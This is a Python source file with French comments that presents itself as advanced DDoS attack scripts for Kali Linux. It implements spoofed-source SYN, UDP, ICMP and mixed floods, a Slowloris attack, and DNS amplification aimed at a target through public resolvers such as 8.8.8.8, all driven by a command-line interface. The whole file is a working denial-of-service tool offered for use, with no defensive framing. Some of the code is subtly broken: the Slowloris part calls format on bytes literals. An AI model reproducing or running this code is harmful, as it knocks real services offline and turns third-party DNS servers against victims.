#!/usr/bin/env python3
"""
Scripts d'attaque DDoS avancés pour Kali Linux
Utilise Scapy pour générer des attaques sophistiquées
"""

import random
import time
import threading
import argparse
import sys
import socket
from scapy.all import *
from scapy.layers.inet import IP, TCP, UDP, ICMP
from scapy.layers.inet6 import IPv6
import multiprocessing as mp

class DDoSAttacker:
    def __init__(self):
        self.running = False
        self.threads = []
        self.stats = {'packets_sent': 0, 'bytes_sent': 0}
        
    def generate_random_ip(self):
        """Génère une adresse IP source aléatoire"""
        return ".".join([str(random.randint(1, 254)) for _ in range(4)])
    
    def syn_flood_attack(self, target_ip, target_port, duration=60, threads=10):
        """Attaque SYN Flood avec sources IP aléatoires"""
        print(f"[SYN FLOOD] Cible: {target_ip}:{target_port}, Durée: {duration}s, Threads: {threads}")
        
        def syn_worker():
            end_time = time.time() + duration
            while time.time() < end_time and self.running:
                try:
                    # Générer paquet SYN avec IP source aléatoire
                    src_ip = self.generate_random_ip()
                    src_port = random.randint(1024, 65535)
                    seq_num = random.randint(1000, 9999)
                    
                    packet = IP(src=src_ip, dst=target_ip) / \
                             TCP(sport=src_port, dport=target_port, 
                                 flags="S", seq=seq_num, window=8192)
                    
                    send(packet, verbose=False)
                    
                    self.stats['packets_sent'] += 1
                    self.stats['bytes_sent'] += len(packet)
                    
                except Exception as e:
                    print(f"[SYN FLOOD] Erreur: {e}")
                    
        self.running = True
        self.threads = []
        
        for i in range(threads):
            t = threading.Thread(target=syn_worker)
            t.start()
            self.threads.append(t)
            
        # Attendre la fin
        time.sleep(duration)
        self.stop_attack()
    
    def udp_flood_attack(self, target_ip, target_port, duration=60, threads=10, payload_size=1024):
        """Attaque UDP Flood avec payloads variables"""
        print(f"[UDP FLOOD] Cible: {target_ip}:{target_port}, Durée: {duration}s, Payload: {payload_size} bytes")
        
        def udp_worker():
            end_time = time.time() + duration
            while time.time() < end_time and self.running:
                try:
                    src_ip = self.generate_random_ip()
                    src_port = random.randint(1024, 65535)
                    
                    # Générer payload aléatoire
                    payload = bytes([random.randint(0, 255) for _ in range(payload_size)])
                    
                    packet = IP(src=src_ip, dst=target_ip) / \
                             UDP(sport=src_port, dport=target_port) / \
                             Raw(load=payload)
                    
                    send(packet, verbose=False)
                    
                    self.stats['packets_sent'] += 1
                    self.stats['bytes_sent'] += len(packet)
                    
                except Exception as e:
                    print(f"[UDP FLOOD] Erreur: {e}")
                    
        self.running = True
        self.threads = []
        
        for i in range(threads):
            t = threading.Thread(target=udp_worker)
            t.start()
            self.threads.append(t)
            
        time.sleep(duration)
        self.stop_attack()
    
    def icmp_flood_attack(self, target_ip, duration=60, threads=10):
        """Attaque ICMP Flood (Ping flood)"""
        print(f"[ICMP FLOOD] Cible: {target_ip}, Durée: {duration}s")
        
        def icmp_worker():
            end_time = time.time() + duration
            while time.time() < end_time and self.running:
                try:
                    src_ip = self.generate_random_ip()
                    
                    packet = IP(src=src_ip, dst=target_ip) / \
                             ICMP(type=8, code=0, id=random.randint(1, 65535))
                    
                    send(packet, verbose=False)
                    
                    self.stats['packets_sent'] += 1
                    self.stats['bytes_sent'] += len(packet)
                    
                except Exception as e:
                    print(f"[ICMP FLOOD] Erreur: {e}")
                    
        self.running = True
        self.threads = []
        
        for i in range(threads):
            t = threading.Thread(target=icmp_worker)
            t.start()
            self.threads.append(t)
            
        time.sleep(duration)
        self.stop_attack()
    
    def mixed_flood_attack(self, target_ip, duration=60, threads=15):
        """Attaque mixte (SYN + UDP + ICMP)"""
        print(f"[MIXED FLOOD] Cible: {target_ip}, Durée: {duration}s")
        
        def mixed_worker():
            end_time = time.time() + duration
            protocols = ['syn', 'udp', 'icmp']
            
            while time.time() < end_time and self.running:
                try:
                    protocol = random.choice(protocols)
                    src_ip = self.generate_random_ip()
                    src_port = random.randint(1024, 65535)
                    
                    if protocol == 'syn':
                        # SYN vers port 80, 443, 22, 8080
                        dst_port = random.choice([80, 443, 22, 8080])
                        packet = IP(src=src_ip, dst=target_ip) / \
                                 TCP(sport=src_port, dport=dst_port, flags="S")
                    
                    elif protocol == 'udp':
                        # UDP vers ports DNS, NTP, DHCP
                        dst_port = random.choice([53, 123, 67, 68])
                        payload = bytes([random.randint(0, 255) for _ in range(512)])
                        packet = IP(src=src_ip, dst=target_ip) / \
                                 UDP(sport=src_port, dport=dst_port) / \
                                 Raw(load=payload)
                    
                    else:  # icmp
                        packet = IP(src=src_ip, dst=target_ip) / \
                                 ICMP(type=8, code=0)
                    
                    send(packet, verbose=False)
                    
                    self.stats['packets_sent'] += 1
                    self.stats['bytes_sent'] += len(packet)
                    
                except Exception as e:
                    print(f"[MIXED FLOOD] Erreur: {e}")
                    
        self.running = True
        self.threads = []
        
        for i in range(threads):
            t = threading.Thread(target=mixed_worker)
            t.start()
            self.threads.append(t)
            
        time.sleep(duration)
        self.stop_attack()
    
    def slowloris_attack(self, target_ip, target_port=80, duration=300, connections=200):
        """Attaque Slowloris (slow HTTP)"""
        print(f"[SLOWLORIS] Cible: {target_ip}:{target_port}, Connexions: {connections}")
        
        def slowloris_worker():
            sockets = []
            
            # Créer connexions initiales
            for i in range(connections):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((target_ip, target_port))
                    
                    # Envoyer requête HTTP partielle
                    s.send(b"GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode())
                    s.send(b"Host: {}\r\n".format(target_ip).encode())
                    s.send(b"User-Agent: Mozilla/5.0\r\n")
                    s.send(b"Accept-Language: en-US,en\r\n")
                    s.send(b"Connection: keep-alive\r\n")
                    
                    sockets.append(s)
                except:
                    pass
            
            print(f"[SLOWLORIS] {len(sockets)} connexions établies")
            
            # Maintenir les connexions ouvertes
            end_time = time.time() + duration
            while time.time() < end_time and self.running:
                try:
                    for s in sockets[:]:
                        try:
                            # Envoyer header supplémentaire pour maintenir la connexion
                            s.send(b"X-a: {}\r\n".format(random.randint(1, 5000)).encode())
                        except:
                            sockets.remove(s)
                    
                    # Recréer connexions fermées
                    while len(sockets) < connections and self.running:
                        try:
                            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            s.settimeout(4)
                            s.connect((target_ip, target_port))
                            s.send(b"GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode())
                            s.send(b"Host: {}\r\n".format(target_ip).encode())
                            sockets.append(s)
                        except:
                            break
                    
                    time.sleep(15)  # Attendre avant le prochain cycle
                    
                except KeyboardInterrupt:
                    break
            
            # Fermer toutes les connexions
            for s in sockets:
                try:
                    s.close()
                except:
                    pass
            
            print(f"[SLOWLORIS] Terminé")
        
        self.running = True
        t = threading.Thread(target=slowloris_worker)
        t.start()
        self.threads = [t]
        
        time.sleep(duration)
        self.stop_attack()
    
    def dns_amplification_attack(self, target_ip, dns_servers=None, duration=60):
        """Attaque par amplification DNS"""
        if dns_servers is None:
            dns_servers = [
                "8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1",
                "208.67.222.222", "208.67.220.220"
            ]
        
        print(f"[DNS AMPLIFICATION] Cible: {target_ip}, Serveurs DNS: {len(dns_servers)}")
        
        def dns_worker():
            end_time = time.time() + duration
            domains = [
                "google.com", "facebook.com", "youtube.com", "amazon.com",
                "wikipedia.org", "twitter.com", "instagram.com", "linkedin.com"
            ]
            
            while time.time() < end_time and self.running:
                try:
                    dns_server = random.choice(dns_servers)
                    domain = random.choice(domains)
                    
                    # Créer requête DNS avec IP source falsifiée (target_ip)
                    packet = IP(src=target_ip, dst=dns_server) / \
                             UDP(sport=random.randint(1024, 65535), dport=53) / \
                             DNS(rd=1, qd=DNSQR(qname=domain, qtype="ANY"))
                    
                    send(packet, verbose=False)
                    
                    self.stats['packets_sent'] += 1
                    self.stats['bytes_sent'] += len(packet)
                    
                except Exception as e:
                    print(f"[DNS AMPLIFICATION] Erreur: {e}")
        
        self.running = True
        self.threads = []
        
        for i in range(10):  # 10 threads pour DNS
            t = threading.Thread(target=dns_worker)
            t.start()
            self.threads.append(t)
            
        time.sleep(duration)
        self.stop_attack()
    
    def stop_attack(self):
        """Arrêter toutes les attaques"""
        print("[STOP] Arrêt des attaques en cours...")
        self.running = False
        
        for t in self.threads:
            if t.is_alive():
                t.join(timeout=2)
        
        print(f"[STATS] Paquets envoyés: {self.stats['packets_sent']}")
        print(f"[STATS] Octets envoyés: {self.stats['bytes_sent']}")
        print("[STOP] Toutes les attaques arrêtées")

def main():
    parser = argparse.ArgumentParser(description="Scripts d'attaque DDoS avancés")
    parser.add_argument("--target", required=True, help="Adresse IP cible")
    parser.add_argument("--attack", required=True, 
                      choices=['syn', 'udp', 'icmp', 'mixed', 'slowloris', 'dns'],
                      help="Type d'attaque")
    parser.add_argument("--port", type=int, default=80, help="Port cible (défaut: 80)")
    parser.add_argument("--duration", type=int, default=60, help="Durée en secondes (défaut: 60)")
    parser.add_argument("--threads", type=int, default=10, help="Nombre de threads (défaut: 10)")
    parser.add_argument("--payload-size", type=int, default=1024, help="Taille payload UDP")
    parser.add_argument("--connections", type=int, default=200, help="Connexions Slowloris")
    
    args = parser.parse_args()
    
    attacker = DDoSAttacker()
    
    try:
        if args.attack == 'syn':
            attacker.syn_flood_attack(args.target, args.port, args.duration, args.threads)
        
        elif args.attack == 'udp':
            attacker.udp_flood_attack(args.target, args.port, args.duration, 
                                    args.threads, args.payload_size)
        
        elif args.attack == 'icmp':
            attacker.icmp_flood_attack(args.target, args.duration, args.threads)
        
        elif args.attack == 'mixed':
            attacker.mixed_flood_attack(args.target, args.duration, args.threads)
        
        elif args.attack == 'slowloris':
            attacker.slowloris_attack(args.target, args.port, args.duration, args.connections)
        
        elif args.attack == 'dns':
            attacker.dns_amplification_attack(args.target, duration=args.duration)
            
    except KeyboardInterrupt:
        print("\n[INTERRUPT] Arrêt demandé par l'utilisateur")
        attacker.stop_attack()
    
    except Exception as e:
        print(f"[ERROR] Erreur durant l'attaque: {e}")
        attacker.stop_attack()

if __name__ == "__main__":
    print("""
╔═══════════════════════════════════════════════════╗
║              Scripts d'Attaque DDoS               ║
║                   Kali Linux                      ║
╚═══════════════════════════════════════════════════╝
    """)
    
    # Vérification des privilèges root pour Scapy
    if os.geteuid() != 0:
        print("[WARNING] Ce script nécessite les privilèges root pour fonctionner correctement")
        print("Utilisez: sudo python3 kali_attack_scripts.py ...")
        sys.exit(1)
    
    main()